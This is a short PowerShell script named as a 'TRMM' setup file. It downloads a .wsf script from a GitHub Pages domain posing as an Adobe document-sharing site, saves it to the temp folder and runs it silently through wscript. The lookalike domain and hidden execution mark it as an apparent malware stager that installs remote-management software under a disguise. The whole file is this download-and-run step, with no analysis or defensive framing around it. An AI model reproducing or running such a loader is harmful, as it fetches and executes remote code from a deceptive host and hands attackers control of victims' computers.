# TRMM-Setup.ps1 (hosted)
$wsfUrl = 'https://adobe-cloud-document-sharing.github.io/tough/TRMM-Bundled.wsf'
$wsf    = Join-Path $env:TEMP 'TRMM-Bundled.wsf'
Invoke-RestMethod $wsfUrl -OutFile $wsf
& "$env:SystemRoot\System32\wscript.exe" $wsf //B
